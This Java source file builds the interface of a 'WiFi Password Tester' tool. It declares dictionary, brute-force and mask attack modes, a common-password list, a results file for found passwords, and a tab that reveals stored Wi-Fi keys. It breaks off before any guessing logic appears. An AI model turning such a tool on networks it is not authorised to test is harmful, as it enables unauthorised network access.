package com.wifitester;

import javax.swing.*;
import javax.swing.border.*;
import javax.swing.plaf.basic.BasicScrollBarUI;
import java.awt.*;
import java.awt.event.*;
import java.awt.geom.*;
import java.io.*;
import java.nio.file.*;
import java.util.*;
import java.util.List;
import java.util.Iterator;
import java.time.LocalTime;
import java.time.format.DateTimeFormatter;
import java.nio.charset.StandardCharsets;
import java.util.regex.*;
import java.util.zip.*;

public class WiFiPasswordTesterGUI extends JFrame {

    // --- Color Palette (switchable; set by applyPalette). Defaults to dark. ---
    private static Color BG_DARK, BG_PANEL, BG_CARD, BG_INPUT, BG_INPUT_ALT;
    private static Color ACCENT, ACCENT_HOVER, ACCENT_SUCCESS, ACCENT_WARN, ACCENT_ERROR;
    private static Color TEXT_PRIMARY, TEXT_SECONDARY, TEXT_MUTED;
    private static Color BORDER_COLOR, BORDER_SUBTLE, PROGRESS_BG, LOG_BG, LOG_FG, BANNER_BG;
    private static boolean darkTheme = true;
    static { applyPalette(true); }

    enum Theme { SYSTEM, LIGHT, DARK }
    private Theme theme = Theme.DARK;

    /** Assigns every palette colour for the dark or light scheme. */
    private static void applyPalette(boolean dark) {
        darkTheme = dark;
        if (dark) {
            BG_DARK      = new Color(0x15, 0x18, 0x1E);
            BG_PANEL     = new Color(0x1B, 0x1F, 0x27);
            BG_CARD      = new Color(0x1E, 0x23, 0x2D);
            BG_INPUT     = new Color(0x26, 0x2C, 0x38);
            BG_INPUT_ALT = new Color(0x2B, 0x31, 0x3F);
            ACCENT         = new Color(0x4F, 0x8C, 0xFF);
            ACCENT_HOVER   = new Color(0x6B, 0x9F, 0xFF);
            ACCENT_SUCCESS = new Color(0x3F, 0xC7, 0x8A);
            ACCENT_WARN    = new Color(0xF4, 0xB1, 0x4E);
            ACCENT_ERROR   = new Color(0xF2, 0x6D, 0x6D);
            TEXT_PRIMARY   = new Color(0xE7, 0xEA, 0xF0);
            TEXT_SECONDARY = new Color(0xA7, 0xAF, 0xBE);
            TEXT_MUTED     = new Color(0x6C, 0x74, 0x84);
            BORDER_COLOR   = new Color(0x31, 0x38, 0x45);
            BORDER_SUBTLE  = new Color(0x2A, 0x30, 0x3C);
            PROGRESS_BG    = new Color(0x22, 0x27, 0x31);
            LOG_BG         = new Color(0x12, 0x15, 0x1A);
            LOG_FG         = new Color(0x9F, 0xD8, 0xB4);
            BANNER_BG      = new Color(0x2A, 0x24, 0x18);
        } else {
            BG_DARK      = new Color(0xF3, 0xF4, 0xF7);
            BG_PANEL     = new Color(0xFF, 0xFF, 0xFF);
            BG_CARD      = new Color(0xFF, 0xFF, 0xFF);
            BG_INPUT     = new Color(0xED, 0xEF, 0xF3);
            BG_INPUT_ALT = new Color(0xE4, 0xE7, 0xED);
            ACCENT         = new Color(0x2F, 0x6F, 0xED);
            ACCENT_HOVER   = new Color(0x4A, 0x82, 0xF0);
            ACCENT_SUCCESS = new Color(0x1F, 0x9D, 0x63);
            ACCENT_WARN    = new Color(0xBE, 0x7A, 0x12);
            ACCENT_ERROR   = new Color(0xD6, 0x45, 0x45);
            TEXT_PRIMARY   = new Color(0x1A, 0x21, 0x29);
            TEXT_SECONDARY = new Color(0x4C, 0x55, 0x63);
            TEXT_MUTED     = new Color(0x8B, 0x94, 0xA3);
            BORDER_COLOR   = new Color(0xD3, 0xD9, 0xE0);
            BORDER_SUBTLE  = new Color(0xE5, 0xE9, 0xEE);
            PROGRESS_BG    = new Color(0xE3, 0xE7, 0xEC);
            LOG_BG         = new Color(0xF6, 0xF8, 0xFA);
            LOG_FG         = new Color(0x0B, 0x6B, 0x3A);
            BANNER_BG      = new Color(0xFF, 0xF3, 0xDC);
        }
    }

    private Lang lang = Lang.EN;

    private boolean isRtl() { return lang == Lang.UR || lang == Lang.AR; }

    private String t(String key) { return Strings.get(lang, key); }


    // --- Fonts ---
    private static final String UI_FAMILY = "Segoe UI";
    private static final Font FONT_TITLE      = new Font(UI_FAMILY, Font.BOLD, 20);
    private static final Font FONT_SUBTITLE   = new Font(UI_FAMILY, Font.PLAIN, 12);
    private static final Font FONT_SECTION    = new Font(UI_FAMILY, Font.BOLD, 12);
    private static final Font FONT_BODY       = new Font(UI_FAMILY, Font.PLAIN, 14);
    private static final Font FONT_BODY_BOLD  = new Font(UI_FAMILY, Font.BOLD, 14);
    private static final Font FONT_SMALL      = new Font(UI_FAMILY, Font.PLAIN, 12);
    private static final Font FONT_MONO       = new Font("Consolas", Font.PLAIN, 13);
    private static final Font FONT_STAT_VALUE = new Font(UI_FAMILY, Font.BOLD, 22);
    private static final Font FONT_STAT_LABEL = new Font(UI_FAMILY, Font.PLAIN, 11);
    private static final Font FONT_BUTTON     = new Font(UI_FAMILY, Font.BOLD, 13);
    private static final Font FONT_PILL       = new Font(UI_FAMILY, Font.BOLD, 12);
    private static final Font FONT_TAB        = new Font(UI_FAMILY, Font.BOLD, 14);
    private static final Font FONT_MENU       = new Font(UI_FAMILY, Font.PLAIN, 15);

    private static final int ARC = 14;

    // --- Attack mode labels ---
    private static final String MODE_DICT   = "Dictionary";
    private static final String MODE_RULES  = "Dictionary + Rules";
    private static final String MODE_BRUTE  = "Brute Force";
    private static final String MODE_MASK   = "Mask / Pattern";

    // Charsets
    private static final String CS_LOWER  = "abcdefghijklmnopqrstuvwxyz";
    private static final String CS_UPPER  = "ABCDEFGHIJKLMNOPQRSTUVWXYZ";
    private static final String CS_DIGITS = "0123456789";
    private static final String CS_SYMBOL = "!@#$%^&*()-_=+";

    // --- Components ---
    private DefaultListModel<WiFiNetwork> networkListModel = new DefaultListModel<>();
    private JList<WiFiNetwork> networkJList = new JList<>(networkListModel);
    private final List<WiFiNetwork> allNetworks = new ArrayList<>();
    private JTextField filterField;
    private JTextField wordlistField;
    private JTextArea logArea;
    private JButton scanButton;
    private JButton startButton;
    private JButton pauseButton;
    private JButton stopButton;
    private JButton browseButton;
    private JButton editButton;

    // Attack mode controls
    private JComboBox<String> modeCombo;
    private JComboBox<String> algoCombo; // 0=Sequential, 1=Smart (WPA-aware), 2=Common-first
    private static final int ALG_CAP = 2_000_000; // dedupe memory bound
    private static final String[] COMMON_PWS = {
        "password","123456","12345678","qwerty","abc123","password1","123456789","111111","1234567890",
        "admin","welcome","monkey","letmein","dragon","sunshine","princess","football","iloveyou","000000",
        "qwerty123","1q2w3e4r","trustno1","654321","superman","12345","changeme","passw0rd","master","hello123",
        "whatever","qazwsx","121212","access","flower","shadow","michael","baseball","computer"
    };
    private JPanel modeConfigCards;
    private CardLayout modeCardLayout;
    private JCheckBox cbLower, cbUpper, cbDigits, cbSymbols;
    private JSpinner bfMinSpinner, bfMaxSpinner;
    private JTextField maskField;
    private JLabel wordlistLabel;
    private JLabel targetLabel;

    // --- Radar tab ---
    private static final String[] TAB_NAMES = {"Tester", "Radar", "Connection", "Profiles"};
    private CardLayout cardLayout;
    private JPanel cards;
    private int currentTab = 0;
    private final List<JButton> tabButtons = new ArrayList<>();
    private RadarPanel radarPanel;
    private JPanel radarLegend;
    private JLabel radarSummary;

    // --- Connection tab ---
    private JLabel cSsid, cState, cSignal, cBand, cChannel, cRadio, cRx, cTx;
    private JLabel cIpv4, cGateway, cDns, cMac, cPing;
    private Sparkline signalSpark;
    private JCheckBox connAutoRefresh;
    private javax.swing.Timer connTimer;
    private volatile String lastGateway = null;

    // --- Profiles tab ---
    private DefaultListModel<String> profileListModel = new DefaultListModel<>();
    private JList<String> profileJList = new JList<>(profileListModel);
    private JLabel pfName, pfAuth, pfCipher, pfConnectMode;
    private JTextField pfKeyField;
    private JButton pfRevealButton;
    private boolean pfKeyRevealed = false;
    private String pfCurrentKey = null;

    // --- Wordlist sync state ---
    private long lastWordlistModified = -1;

    // --- Stats labels ---
    private JLabel totalLabel, doneLabel, remainingLabel, elapsedLabel, etaLabel, speedLabel;
    private StatusPill statusPill;
    private JLabel currentPasswordLabel;
    private JProgressBar progressBar;

    // --- Timeout config (fixed) ---
    private static final double DEFAULT_TIMEOUT_SEC = 0.8;

    // --- Menu items that depend on state ---
    private JMenuItem saveFoundItem;

    // --- State ---
    private volatile boolean stopRequested = false;
    private volatile boolean paused = false;
    private int totalPasswords = 0;
    private int testedPasswords = 0;
    private long startTime = 0;
    private String foundPassword = null;
    private String foundSsid = null;
    private File resultsFile = new File("found_passwords.xlsx");
    private javax.swing.Timer uiTimer;

    public WiFiPasswordTesterGUI() {
        setTitle("WiFi Password Tester");
        setIconImages(appIcons());
        setDefaultCloseOperation(JFrame.EXIT_ON_CLOSE);
        setSize(980, 880);
        setMinimumSize(new Dimension(860, 720));
        setLocationRelativeTo(null);

        theme = loadThemePref();
        try { lang = Lang.valueOf(PREFS.get("lang", "EN")); } catch (Exception e) { lang = Lang.EN; }
        applyPalette(resolveDark(theme));
        applyUiManagerColors();
        migrateLegacyResults();

        buildUi();
        applyOrientation();

        connTimer = new javax.swing.Timer(2500, e -> refreshConnection());
        connTimer.setRepeats(true);

        uiTimer = new javax.swing.Timer(1000, e -> updateTimerLabels());
        uiTimer.setRepeats(true);

        addWindowFocusListener(new WindowAdapter() {
            @Override public void windowGainedFocus(WindowEvent e) { syncWordlist(true); }
        });

        javax.swing.Timer syncTimer = new javax.swing.Timer(1500, e -> syncWordlist(true));
        syncTimer.setRepeats(true);
        syncTimer.start();

        SwingUtilities.invokeLater(() -> recomputeEstimate());

        // Warn once at startup if this device has no Wi-Fi adapter.
        new Thread(() -> { if (!isWifiAvailable()) showNoWifiDialog(); }).start();
    }

    /** Builds the menu bar and the whole content pane; called at startup and on theme change. */
    private void buildUi() {
        setJMenuBar(null); // using an in-app menu strip instead of the native menu bar

        JPanel root = new JPanel(new BorderLayout());
        root.setBackground(BG_DARK);
        setContentPane(root);

        root.add(createHeader(), BorderLayout.NORTH);

        JPanel body = new JPanel();
        body.setLayout(new BoxLayout(body, BoxLayout.Y_AXIS));
        body.setBackground(BG_DARK);
        body.setBorder(new EmptyBorder(18, 20, 20, 20));

        body.add(createDisclaimerBanner());
        body.add(Box.createVerticalStrut(16));
        body.add(createNetworkSection());
        body.add(Box.createVerticalStrut(14));
        body.add(createAttackSection());
        body.add(Box.createVerticalStrut(14));
        body.add(createStatsSection());
        body.add(Box.createVerticalStrut(14));
        body.add(createLogSection());

        JScrollPane bodyScroll = new JScrollPane(body,
                JScrollPane.VERTICAL_SCROLLBAR_AS_NEEDED,
                JScrollPane.HORIZONTAL_SCROLLBAR_NEVER);
        bodyScroll.setBorder(null);
        bodyScroll.getViewport().setBackground(BG_DARK);
        bodyScroll.getVerticalScrollBar().setUnitIncrement(18);
        styleScrollBar(bodyScroll);

        // Card stack holding the four pages.
        cardLayout = new CardLayout();
        cards = new JPanel(cardLayout);
        cards.setBackground(BG_DARK);
        cards.add(bodyScroll, TAB_NAMES[0]);
        cards.add(createRadarTab(), TAB_NAMES[1]);
        cards.add(createConnectionTab(), TAB_NAMES[2]);
        cards.add(createProfilesTab(), TAB_NAMES[3]);

        // Single bar: tab buttons on the left, menu buttons on the right.
        JPanel tabBar = new JPanel(new BorderLayout());
        tabBar.setBackground(BG_PANEL);
        tabBar.setBorder(new MatteBorder(0, 0, 1, 0, BORDER_COLOR));

        VectorIcon.Kind[] tabIcons = {VectorIcon.Kind.TARGET, VectorIcon.Kind.WIFI, VectorIcon.Kind.CHART, VectorIcon.Kind.LOCK};
        Color[] tabIconColors = {ACCENT, ACCENT_SUCCESS, ACCENT_WARN, new Color(0xB4, 0x8C, 0xFF)};
        JPanel tabsLeft = new JPanel(new FlowLayout(FlowLayout.LEFT, 2, 0));
        tabsLeft.setOpaque(false);
        tabsLeft.setBorder(new EmptyBorder(4, 8, 0, 0));

        // Menu button first (left) — styled as a distinct chip so it doesn't read as a tab.
        JButton hamburger = new JButton(t("menu")) {
            @Override protected void paintComponent(Graphics g) {
                Graphics2D g2 = (Graphics2D) g.create();
                g2.setRenderingHint(RenderingHints.KEY_ANTIALIASING, RenderingHints.VALUE_ANTIALIAS_ON);
                g2.setColor(getModel().isRollover() ? BG_INPUT_ALT : BG_INPUT);
                g2.fill(new RoundRectangle2D.Float(0, 0, getWidth(), getHeight(), 10, 10));
                g2.setColor(BORDER_COLOR);
                g2.setStroke(new BasicStroke(1f));
                g2.draw(new RoundRectangle2D.Float(0.5f, 0.5f, getWidth() - 1, getHeight() - 1, 10, 10));
                g2.dispose();
                super.paintComponent(g);
            }
        };
        hamburger.setFont(FONT_BODY_BOLD);
        hamburger.setForeground(TEXT_SECONDARY);
        hamburger.setIcon(new VectorIcon(VectorIcon.Kind.MENU, 16, ACCENT));
        hamburger.setIconTextGap(8);
        hamburger.setFocusPainted(false);
        hamburger.setBorderPainted(false);
        hamburger.setContentAreaFilled(false);
        hamburger.setOpaque(false);
        hamburger.setCursor(Cursor.getPredefinedCursor(Cursor.HAND_CURSOR));
        hamburger.setBorder(new EmptyBorder(8, 16, 8, 16));
        hamburger.addMouseListener(new MouseAdapter() {
            @Override public void mouseEntered(MouseEvent e) { hamburger.setForeground(TEXT_PRIMARY); hamburger.repaint(); }
            @Override public void mouseExited(MouseEvent e) { hamburger.setForeground(TEXT_SECONDARY); hamburger.repaint(); }
        });
        hamburger.addActionListener(e -> buildMenuPopup().show(hamburger, 0, hamburger.getHeight() + 2));
        JPanel hamWrap = new JPanel(new FlowLayout(FlowLayout.LEFT, 0, 7));
        hamWrap.setOpaque(false);
        hamWrap.add(hamburger);
        tabsLeft.add(hamWrap);

        // Vertical divider between the menu chip and the tabs.
        JPanel divider = new JPanel();
        divider.setOpaque(true);
        divider.setBackground(BORDER_COLOR);
        divider.setPreferredSize(new Dimension(1, 26));
        JPanel divWrap = new JPanel(new FlowLayout(FlowLayout.CENTER, 10, 10));
        divWrap.setOpaque(false);
        divWrap.add(divider);
        tabsLeft.add(divWrap);

        tabButtons.clear();
        for (int i = 0; i < TAB_NAMES.length; i++) {
            JButton tb = makeTabButton(i, tabIcons[i], tabIconColors[i]);
            tabButtons.add(tb);
            tabsLeft.add(tb);
        }
        tabBar.add(tabsLeft, BorderLayout.WEST);

        JPanel center = new JPanel(new BorderLayout());
        center.setBackground(BG_DARK);
        center.add(tabBar, BorderLayout.NORTH);
        center.add(cards, BorderLayout.CENTER);
        root.add(center, BorderLayout.CENTER);

        registerShortcuts();
        selectTab(currentTab);
    }

    /** A flat, themed tab-strip button that highlights when active. */
    private JButton makeTabButton(int index, VectorIcon.Kind kind, Color iconColor) {
        JButton b = new JButton(t("tab." + TAB_NAMES[index].toLowerCase())) {
            @Override protected void paintComponent(Graphics g) {
                Graphics2D g2 = (Graphics2D) g.create();
                g2.setRenderingHint(RenderingHints.KEY_ANTIALIASING, RenderingHints.VALUE_ANTIALIAS_ON);
                boolean active = index == currentTab;
                int w = getWidth(), h = getHeight();
                if (active) {
                    g2.setColor(BG_CARD);
                    g2.fill(new RoundRectangle2D.Float(0, 0, w, h + 12, 12, 12));
                    g2.setColor(ACCENT);
                    g2.fillRect(0, h - 3, w, 3);
                } else if (getModel().isRollover()) {
                    g2.setColor(BG_INPUT);
                    g2.fill(new RoundRectangle2D.Float(2, 3, w - 4, h - 4, 10, 10));
                }
                g2.dispose();
                super.paintComponent(g);
            }
        };
        b.setFont(FONT_TAB);
        b.setForeground(index == currentTab ? TEXT_PRIMARY : TEXT_SECONDARY);
        b.setIcon(new VectorIcon(kind, 16, iconColor));
        b.setIconTextGap(8);
        b.setFocusPainted(false);
        b.setBorderPainted(false);
        b.setContentAreaFilled(false);
        b.setOpaque(false);
        b.setCursor(Cursor.getPredefinedCursor(Cursor.HAND_CURSOR));
        b.setBorder(new EmptyBorder(11, 18, 12, 18));
        b.addActionListener(e -> selectTab(index));
        return b;
    }

    private void selectTab(int index) {
        if (index < 0 || index >= TAB_NAMES.length) return;
        currentTab = index;
        if (cardLayout != null && cards != null) cardLayout.show(cards, TAB_NAMES[index]);
        for (int i = 0; i < tabButtons.size(); i++) {
            JButton b = tabButtons.get(i);
            b.setForeground(i == index ? TEXT_PRIMARY : TEXT_SECONDARY);
            b.repaint();
        }
        onTabChanged();
    }

    // ==================== Theme handling ====================

    private static final java.util.prefs.Preferences PREFS =
            java.util.prefs.Preferences.userNodeForPackage(WiFiPasswordTesterGUI.class);

    private Theme loadThemePref() {
        try { return Theme.valueOf(PREFS.get("theme", "DARK")); }
        catch (Exception e) { return Theme.DARK; }
    }

    private boolean resolveDark(Theme t) {
        if (t == Theme.DARK) return true;
        if (t == Theme.LIGHT) return false;
        return systemIsDark(); // SYSTEM
    }

    private boolean systemIsDark() {
        String out = runCapture("reg", "query",
                "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Themes\\Personalize", "/v", "AppsUseLightTheme");
        Matcher m = Pattern.compile("AppsUseLightTheme\\s+REG_DWORD\\s+0x([0-9a-fA-F]+)").matcher(out);
        if (m.find()) return Integer.parseInt(m.group(1), 16) == 0; // 0 = dark apps
        return true;
    }

    private void setTheme(Theme t) {
        theme = t;
        try { PREFS.put("theme", t.name()); } catch (Exception ignored) {}
        applyPalette(resolveDark(t));
        rebuildUi();
    }

    private void setLang(Lang l) {
        lang = l;
        try { PREFS.put("lang", l.name()); } catch (Exception ignored) {}
        rebuildUi();
    }

    /** Rebuilds the whole UI (for theme/language changes) while preserving live state. */
    private void rebuildUi() {
        if (radarPanel != null) radarPanel.stop();
        if (connTimer != null) connTimer.stop();
        String logText = logArea != null ? logArea.getText() : "";
        String wl = wordlistField != null ? wordlistField.getText() : "wordlist.txt";
        String filter = filterField != null ? filterField.getText() : "";
        WiFiNetwork sel = networkJList != null ? networkJList.getSelectedValue() : null;
        int tab = currentTab;

        applyUiManagerColors();
        buildUi();
        applyOrientation();

        if (wordlistField != null) wordlistField.setText(wl);
        if (filterField != null) filterField.setText(filter);
        applyNetworkFilter();
        if (sel != null && networkJList != null) networkJList.setSelectedValue(sel, true);
        if (logArea != null) logArea.setText(logText);
        if (foundPassword != null && saveFoundItem != null) saveFoundItem.setEnabled(true);
        updateTargetLabel();
        selectTab(tab);

        SwingUtilities.updateComponentTreeUI(this);
        applyOrientation();
        revalidate();
        repaint();
    }

    /** Always left-to-right: only the text is translated, the layout never mirrors (even for Urdu/Arabic). */
    private void applyOrientation() {
        applyOrientationRec(getContentPane(), ComponentOrientation.LEFT_TO_RIGHT);
    }

    private void applyOrientationRec(Component c, ComponentOrientation o) {
        c.setComponentOrientation(o);
        if (c instanceof Container) {
            for (Component ch : ((Container) c).getComponents()) applyOrientationRec(ch, o);
        }
    }

    // ==================== In-app menu strip (replaces the native menu bar) ====================

    private JPopupMenu styledPopup() {
        JPopupMenu p = new JPopupMenu();
        p.setBackground(BG_PANEL);
        p.setBorder(new CompoundBorder(new RoundBorder(10, BORDER_COLOR), new EmptyBorder(4, 0, 4, 0)));
        return p;
    }

    private JMenu styledSubmenu(String title, VectorIcon.Kind icon) {
        JMenu m = new JMenu(title);
        m.setForeground(TEXT_PRIMARY);
        m.setBackground(BG_PANEL);
        m.setFont(FONT_MENU);
        m.setBorder(new EmptyBorder(7, 14, 7, 18));
        if (icon != null) { m.setIcon(new VectorIcon(icon, 15, TEXT_SECONDARY)); m.setIconTextGap(9); }
        return m;
    }

    /** The single consolidated menu opened by the ☰ button: File / Tools / View / Help as submenus. */
    private JPopupMenu buildMenuPopup() {
        JPopupMenu root = styledPopup();

        JMenu file = styledSubmenu(t("menu.file"), VectorIcon.Kind.LOG);
        file.add(menuItem(t("menu.open_wordlist"), KeyEvent.VK_O, e -> browseWordlist()));
        file.add(menuItem(t("menu.save_log"), KeyEvent.VK_S, e -> saveLog()));
        saveFoundItem = menuItem(t("menu.save_found"), 0, e -> saveFoundPassword());
        saveFoundItem.setEnabled(foundPassword != null);
        file.add(saveFoundItem);
        file.addSeparator();
        file.add(menuItem(t("menu.open_results"), 0, e -> openResultsFile()));
        file.add(menuItem(t("menu.set_results"), 0, e -> chooseResultsFile()));
        file.addSeparator();
        file.add(menuItem(t("menu.exit"), 0, e -> dispose()));
        root.add(file);

        JMenu tools = styledSubmenu(t("menu.tools"), VectorIcon.Kind.EDIT);
        tools.add(menuItem(t("menu.gen_common"), 0, e -> generateCommonWordlist()));
        tools.add(menuItem(t("menu.gen_numeric"), 0, e -> generateNumericWordlist()));
        tools.addSeparator();
        tools.add(menuItem(t("menu.rescan"), KeyEvent.VK_R, e -> scanNetworks()));
        tools.add(menuItem(t("menu.disconnect"), 0, e -> disconnectWifi()));
        tools.addSeparator();
        tools.add(menuItem(t("menu.ping"), 0, e -> pingGatewayTool()));
        tools.add(menuItem(t("menu.flushdns"), 0, e -> flushDnsTool()));
        tools.add(menuItem(t("menu.wifi_settings"), 0, e -> openWifiSettings()));
        tools.addSeparator();
        tools.add(menuItem(t("menu.cleanup"), 0, e -> cleanupToolProfiles()));
        tools.addSeparator();
        tools.add(menuItem(t("menu.copy_log"), 0, e -> copyLog()));
        tools.add(menuItem(t("menu.clear_log"), KeyEvent.VK_L, e -> { if (logArea != null) logArea.setText(""); }));
        root.add(tools);

        JMenu view = styledSubmenu(t("menu.view"), VectorIcon.Kind.CHART);
        JMenu themeMenu = styledSubmenu(t("sub.theme"), null);
        ButtonGroup themeGroup = new ButtonGroup();
        themeMenu.add(themeRadio(t("opt.system"), Theme.SYSTEM, themeGroup));
        themeMenu.add(themeRadio(t("opt.light"), Theme.LIGHT, themeGroup));
        themeMenu.add(themeRadio(t("opt.dark"), Theme.DARK, themeGroup));
        view.add(themeMenu);
        JMenu langMenu = styledSubmenu(t("sub.language"), VectorIcon.Kind.GLOBE);
        ButtonGroup langGroup = new ButtonGroup();
        for (Lang lg : Lang.values()) langMenu.add(langRadio(lg, langGroup));
        view.add(langMenu);
        view.addSeparator();
        JCheckBoxMenuItem onTop = new JCheckBoxMenuItem(t("opt.ontop"));
        styleMenuItem(onTop);
        onTop.setSelected(isAlwaysOnTop());
        onTop.addActionListener(e -> setAlwaysOnTop(onTop.isSelected()));
        view.add(onTop);
        root.add(view);

        JMenu help = styledSubmenu(t("menu.help"), VectorIcon.Kind.WARNING);
        help.add(menuItem(t("menu.shortcuts"), 0, e -> showShortcuts()));
        help.add(menuItem(t("menu.legal"), 0, e -> showLegal()));
        help.addSeparator();
        help.add(menuItem(t("menu.about"), 0, e -> showAbout()));
        root.add(help);

        return root;
    }

    private JRadioButtonMenuItem langRadio(Lang l, ButtonGroup group) {
        JRadioButtonMenuItem item = new JRadioButtonMenuItem(l.label, lang == l);
        item.setBackground(BG_PANEL);
        item.setForeground(TEXT_PRIMARY);
        item.setFont(FONT_MENU);
        item.setBorder(new EmptyBorder(6, 12, 6, 18));
        item.addActionListener(e -> { if (lang != l) setLang(l); });
        group.add(item);
        return item;
    }

    /** Window-level key bindings so shortcuts still work without a menu bar. */
    private void registerShortcuts() {
        JRootPane rp = getRootPane();
        if (rp == null) return;
        int mod = Toolkit.getDefaultToolkit().getMenuShortcutKeyMask();
        bindKey(rp, KeyStroke.getKeyStroke(KeyEvent.VK_O, mod), "openWordlist", this::browseWordlist);
        bindKey(rp, KeyStroke.getKeyStroke(KeyEvent.VK_S, mod), "saveLog", this::saveLog);
        bindKey(rp, KeyStroke.getKeyStroke(KeyEvent.VK_R, mod), "rescan", this::scanNetworks);
        bindKey(rp, KeyStroke.getKeyStroke(KeyEvent.VK_L, mod), "clearLog", () -> { if (logArea != null) logArea.setText(""); });
    }

    private void bindKey(JComponent c, KeyStroke ks, String name, Runnable r) {
        c.getInputMap(JComponent.WHEN_IN_FOCUSED_WINDOW).put(ks, name);
        c.getActionMap().put(name, new AbstractAction() {
            @Override public void actionPerformed(ActionEvent e) { r.run(); }
        });
    }

    private JRadioButtonMenuItem themeRadio(String label, Theme t, ButtonGroup group) {
        JRadioButtonMenuItem item = new JRadioButtonMenuItem(label, theme == t);
        item.setBackground(BG_PANEL);
        item.setForeground(TEXT_PRIMARY);
        item.setFont(FONT_MENU);
        item.setBorder(new EmptyBorder(6, 12, 6, 18));
        item.addActionListener(e -> { if (theme != t) setTheme(t); });
        group.add(item);
        return item;
    }

    private JMenuItem menuItem(String text, int accelKey, ActionListener action) {
        JMenuItem item = new JMenuItem(text);
        styleMenuItem(item);
        if (accelKey != 0) {
            item.setAccelerator(KeyStroke.getKeyStroke(accelKey, Toolkit.getDefaultToolkit().getMenuShortcutKeyMask()));
        }
        item.addActionListener(action);
        return item;
    }

    private void styleMenuItem(JMenuItem item) {
        item.setBackground(BG_PANEL);
        item.setForeground(TEXT_PRIMARY);
        item.setFont(FONT_MENU);
        item.setBorder(new EmptyBorder(7, 14, 7, 20));
    }

    // ==================== UI Building ====================

    private JPanel createHeader() {
        JPanel header = new JPanel(new BorderLayout(14, 0));
        header.setBackground(BG_PANEL);
        header.setBorder(new CompoundBorder(
                new MatteBorder(0, 0, 1, 0, BORDER_COLOR),
                new EmptyBorder(16, 22, 16, 22)));

        JPanel left = new JPanel(new BorderLayout(14, 0));
        left.setOpaque(false);
        left.add(new LogoBadge(40), BorderLayout.WEST);

        JPanel titleBox = new JPanel();
        titleBox.setOpaque(false);
        titleBox.setLayout(new BoxLayout(titleBox, BoxLayout.Y_AXIS));

        JLabel title = new JLabel("WiFi Password Tester");
        title.setFont(FONT_TITLE);
        title.setForeground(TEXT_PRIMARY);
        title.setAlignmentX(Component.LEFT_ALIGNMENT);

        JLabel subtitle = new JLabel(t("subtitle"));
        subtitle.setFont(FONT_SUBTITLE);
        subtitle.setForeground(TEXT_MUTED);
        subtitle.setAlignmentX(Component.LEFT_ALIGNMENT);

        titleBox.add(title);
        titleBox.add(Box.createVerticalStrut(2));
        titleBox.add(subtitle);
        left.add(titleBox, BorderLayout.CENTER);
        header.add(left, BorderLayout.WEST);

        statusPill = new StatusPill(t("st.ready"), TEXT_SECONDARY);
        JPanel rightWrap = new JPanel(new GridBagLayout());
        rightWrap.setOpaque(false);
        rightWrap.add(statusPill);
        header.add(rightWrap, BorderLayout.EAST);

        return header;
    }

    private JComponent createDisclaimerBanner() {
        RoundedPanel banner = new RoundedPanel(ARC, BANNER_BG);
        banner.setLayout(new BorderLayout(10, 0));
        banner.setBorder(new EmptyBorder(10, 14, 10, 14));
        banner.setAlignmentX(Component.LEFT_ALIGNMENT);

        JLabel icon = new JLabel(new VectorIcon(VectorIcon.Kind.WARNING, 18, ACCENT_WARN));
        banner.add(icon, BorderLayout.WEST);

        JLabel text = new JLabel("<html><b style='color:" + hex(ACCENT_WARN) + "'>" + t("banner.bold") + "</b> "
                + "<span style='color:" + hex(TEXT_SECONDARY) + "'>" + t("banner.text") + "</span></html>");
        text.setFont(FONT_SMALL);
        banner.add(text, BorderLayout.CENTER);

        clampHeight(banner);
        return banner;
    }

    private static String hex(Color c) {
        return String.format("#%02X%02X%02X", c.getRed(), c.getGreen(), c.getBlue());
    }

    private JPanel createNetworkSection() {
        JPanel card = createCard(t("sec.networks"), VectorIcon.Kind.WIFI);

        JPanel content = new JPanel(new BorderLayout(10, 10));
        content.setOpaque(false);

        JPanel topRow = new JPanel(new BorderLayout(10, 0));
        topRow.setOpaque(false);

        scanButton = createStyledButton(t("btn.scan"), ButtonStyle.PRIMARY);
        scanButton.addActionListener(e -> scanNetworks());
        JPanel btnPanel = new JPanel(new FlowLayout(FlowLayout.LEFT, 0, 0));
        btnPanel.setOpaque(false);
        btnPanel.add(scanButton);
        topRow.add(btnPanel, BorderLayout.WEST);

        filterField = new RoundTextField("");
        filterField.setFont(FONT_BODY);
        filterField.putClientProperty("placeholder", t("lbl.filter"));
        filterField.getDocument().addDocumentListener(new SimpleDoc(() -> applyNetworkFilter()));
        JPanel filterWrap = new JPanel(new BorderLayout());
        filterWrap.setOpaque(false);
        filterWrap.setPreferredSize(new Dimension(240, 40));
        filterWrap.add(filterField, BorderLayout.CENTER);
        topRow.add(filterWrap, BorderLayout.EAST);

        content.add(topRow, BorderLayout.NORTH);

        networkJList.setSelectionMode(ListSelectionModel.SINGLE_SELECTION);
        networkJList.setBackground(BG_INPUT);
        networkJList.setForeground(TEXT_PRIMARY);
        networkJList.setFont(FONT_BODY);
        networkJList.setFixedCellHeight(40);
        networkJList.setBorder(new EmptyBorder(4, 4, 4, 4));
        networkJList.setCellRenderer(new NetworkCellRenderer());
        networkJList.addListSelectionListener(e -> { if (!e.getValueIsAdjusting()) updateTargetLabel(); });

        JScrollPane listScroll = new JScrollPane(networkJList);
        listScroll.setPreferredSize(new Dimension(0, 140));
        listScroll.setBorder(new RoundBorder(ARC - 4, BORDER_COLOR));
        listScroll.getViewport().setBackground(BG_INPUT);
        styleScrollBar(listScroll);
        content.add(listScroll, BorderLayout.CENTER);

        card.add(content, BorderLayout.CENTER);
        clampHeight(card);
        return card;
    }

    private JPanel createAttackSection() {
        JPanel card = createCard(t("sec.attack"), VectorIcon.Kind.TARGET);

        // Reuse the card's "ATTACK" header and add an active-target chip on the right.
        Component attackHeader = ((BorderLayout) card.getLayout()).getLayoutComponent(BorderLayout.NORTH);
        card.remove(attackHeader);
        JPanel headerRow = new JPanel(new BorderLayout());
        headerRow.setOpaque(false);
        headerRow.add(attackHeader, BorderLayout.WEST);
        targetLabel = new JLabel(t("lbl.notarget"));
        targetLabel.setFont(FONT_PILL);
        targetLabel.setForeground(TEXT_MUTED);
        targetLabel.setIcon(new VectorIcon(VectorIcon.Kind.TARGET, 13, TEXT_MUTED));
        targetLabel.setIconTextGap(6);
        headerRow.add(targetLabel, BorderLayout.EAST);
        card.add(headerRow, BorderLayout.NORTH);

        JPanel content = new JPanel(new BorderLayout(8, 12));
        content.setOpaque(false);

        // ---- North stack: mode row + wordlist row + mode config cards ----
        JPanel stack = new JPanel();
        stack.setOpaque(false);
        stack.setLayout(new BoxLayout(stack, BoxLayout.Y_AXIS));

        // Mode row
